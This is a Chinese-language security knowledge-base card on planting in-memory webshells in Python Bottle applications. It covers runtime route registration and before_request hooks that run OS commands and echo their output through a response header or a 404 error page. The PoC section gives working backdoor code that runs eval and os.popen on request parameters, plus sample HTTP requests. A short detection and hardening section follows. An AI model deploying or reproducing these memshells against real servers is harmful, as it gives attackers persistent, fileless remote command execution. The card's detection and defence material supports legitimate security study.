---
id: web-python-framework-bottle-route-addhook-runtime-memshell
title: Bottle 框架内存马：运行时注册 route 或 add_hook('before_request') 钩子，经响应头/abort 回显命令
type: scenario
domain: web
path: web/python/framework
technique: bottle-runtime-route-addhook-memshell
tags:
- web
- python
- bottle
- memshell
- add-hook
- route
- lambda
- persistence
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1022
  verified_at: '2026-12-10T03:57:58+08:00'
  notes: 已对照原文核对：app.route(path,method,lambda) 直接传 callback、@error(404)+@app.route 组合、add_hook(before_request/after_request/app_reset) 的 insert/append 逻辑、response.set_header(X-Flag, base64(os.popen(whoami))) 回显、abort(404, os.popen(request.query.get(a)).read()) 单请求回显均与原文一致。补读图 22（GET /c 200 且控制台打印 1）、24（__hook_names/__hook_reversed 源码）、30（BaseResponse/HTTPResponse）、32（X-Flag 头 base64 解码出主机用户名）、34（404 错误页正文为 dir 输出）证实卡片各回显通道。未验证点：多 worker 部署需逐进程注入、app 对象获取的 gc/默认 app 路径属推断；其余 11 张为同内容截图策略性未读。原文未标注受影响版本，未设置 affected_versions 正确。
url: /docs/web/python/framework/web-python-framework-bottle-route-addhook-runtime-memshell/
draft: false
kb_aliases:
- Bottle 内存马
- bottle add_hook 内存马
- Bottle 动态路由
- before_request 钩子后门
- Bottle 无文件后门
- bottle route lambda
---

## 一句话结论

在已有 Python 代码执行原语（SSTI 的 `eval`、反序列化等）的 Bottle 应用中，可以直接调用 Bottle 对象的 `route()` 在运行时注册一个带 lambda 回调的恶意路由，或用 `add_hook('before_request', lambda: ...)` 注册每次请求前都执行的钩子：钩子内执行系统命令，并借 `bottle.response.set_header()` 把结果写进响应头、或用 `bottle.abort(code, text)` 直接回显，形成不落盘、随进程存活到重启的内存马。

## 原理

- **Bottle 的路由是可变的运行时对象**：`Bottle.route(path, method, callback)` 支持直接传 callback（`app.route("/c", "GET", lambda: print(1))` 等价于装饰器写法）；`decorator` 内把 `Route(self, rule, verb, callback, ...)` 逐个 `add_route()` 到 app 的 Router。攻击者拿到 app 对象后即可注册任意路径与回调，不需要 `def`、不需要文件。
- **装饰器与 error handler 复用**：常见写法 `@error(404)` + `@app.route("/memshell")` 让同一个函数既是路由又是 404 处理器；回调内 `eval(request.params.get('cmd'))` 直接执行命令并 `template("Hello:{{result}}", result)` 回显。
- **钩子是无路径依赖的持久触发点**：`add_hook(name, func)` 支持 `before_request`（每个请求在路由前执行，上下文可用）、`after_request`（请求后执行）、`app_reset`。注册 `before_request` 后，访问任意路径都会执行恶意 lambda，不依赖新增 URL 是否被代理/路由放行。
- **回显通道**：
  - `bottle.response.set_header('X-Flag', base64.b64encode(os.popen(cmd).read()))`：把命令输出塞进响应头，随后访问任意正常路由即可在响应头看到；
  - `bottle.abort(404, os.popen(request.query.get('a')).read())`：`abort()` 直接 `raise HTTPError(code, text)`，把命令输出作为错误页文本返回，单请求即可回显。
- **为什么常驻**：路由表与钩子表注册在进程内的 Bottle app 对象上，与文件、模板、组件注册无关；删除原始注入点文件后仍生效，重启进程/热重载才清除。多进程部署（多个 worker）需分别注入，或选择共享同一 app 实例的进程。
- **对象获取**：若注入点的 eval 上下文里已有 `app`（如题目写法）直接使用；否则可尝试 `__import__('bottle').app()` 取默认 app，或经 `gc.get_objects()`/模块 globals 找到目标 `Bottle` 实例。

## 触发条件

- 应用使用 Bottle，且攻击者已具备一次任意 Python 代码执行/表达式求值能力（SSTI、eval、反序列化、调试控制台等）；
- 代码执行上下文可拿到应用使用的 `Bottle` 实例（直接变量、默认 `bottle.app()` 或对象图搜索）；
- 服务进程不重启；多 worker 部署时需覆盖承载请求的进程；
- 回显依赖响应头或错误页未被网关过滤。

## 利用步骤

1. 确认代码执行原语（如 SSTI `{{...}}`、`eval` 参数）与可用的 `app` 对象。
2. 注册路由：`app.route("/memshell", "GET", lambda: eval(request.params.get('cmd')))`，或按原文用 `@error(404)` + `@app.route` 组合；回调内读参数、执行命令、返回结果。
3. 注册钩子（可选，更隐蔽）：`app.add_hook('before_request', lambda: __import__('bottle').response.set_header('X-Flag', __import__('base64').b64encode(__import__('os').popen("whoami").read().encode()).decode()))`，随后访问任意正常路由查看响应头。
4. 或使用 abort 直接回显：`app.add_hook('before_request', lambda: __import__('bottle').abort(404, __import__('os').popen(request.query.get('a')).read()))`。
5. 删除原始注入文件/断开初始通道后，访问 `/memshell?cmd=...` 或任意路径验证持久性。
6. 清理：重启进程；或枚举 app.routes 与 `_hooks` 移除恶意项。

## PoC

```python
# 变体一：运行时路由（原文 v0.13.2 示例的 lambda 版）
app.route("/c", "GET", lambda: print(1))

# 原文自定义路由 memshell（eval 参数）
from bottle import template, Bottle, request, error
@error(404)
@app.route("/memshell")
def index():
    result = eval(request.params.get('cmd'))
    return template("Hello:{{result}}", result)

# 变体二：before_request 钩子 + 响应头回显（访问任意路径后看 X-Flag）
app.add_hook('before_request', lambda: __import__('bottle').response.set_header(
    'X-Flag',
    __import__('base64').b64encode(
        __import__('os').popen("whoami").read().encode('utf-8')
    ).decode('utf-8')))

# 变体三：abort 直接回显（任意路径带 ?a= 命令）
app.add_hook('before_request', lambda: __import__('bottle').abort(
    404, __import__('os').popen(request.query.get('a')).read()))
```

```http
GET /memshell?cmd=__import__('os').popen('id').read() HTTP/1.1
Host: target:8888
# 或
GET /?a=id HTTP/1.1
Host: target:8888
# 响应 404 页面正文即 id 输出（abort 变体）；或任意响应头出现 X-Flag
```

## 变体与关联

- [[web-python-framework-flask-route-registration-memshell]]、[[web-python-framework-flask-hook-registry-memshell]]、[[web-python-framework-flask-teardown-hook-memshell]] 是 Flask 的同类「运行时路由/钩子注册」内存马；[[web-python-framework-pyramid-runtime-route-memshell-commit]] 是 Pyramid 的 add_route/add_view（需 commit）；本卡为 Bottle 的 route/add_hook 机制，API 与回显方式不同。
- [[web-python-framework-fastapi-jinja2-ssti-add-api-route-memshell]]、[[web-python-framework-fastapi-gc-asgi-middleware-memshell]] 是 FastAPI 路线；[[web-python-framework-wsgiref-server-application-overwrite-memshell]] 是更底层的 WSGI 应用替换。
- 变体：把恶意逻辑注册到 `after_request` 或 `error(404)` handler；多 worker 场景可在每个进程首次请求时惰性注册；无回显时可外带（requests/urllib 到攻击者服务）。
- 边界：进程重启/重载清空；不同 Bottle 版本内部属性（`_hooks`、router）略有差异；若应用用 `bottle.run(app=custom_app)`，需找到该实例而非默认 app。

## 检测与防御

- 运行时排查：枚举 `app.routes`/router 规则与 `app._hooks`（before_request/after_request），查找 lambda 回调、异常路径（如 `/memshell`、随机短路径）与含 `eval/os.popen` 的函数；堆 dump/对象图搜索 `Route` 与 `HTTPError` 相关可疑回调。
- 代码侧：不要在模板/eval 中暴露可执行任意 Python 的入口；固定模板上下文与允许对象；禁用调试模式上线。
- 网关/响应侧：异常响应头（X-Flag）与 404 页面夹带命令输出可作为检测特征；进程重启后复核路由表。
- 加固：以最小权限运行；多进程部署结合 RASP 监控运行时路由/钩子注册（`Bottle.add_route`/`add_hook` 调用栈）。
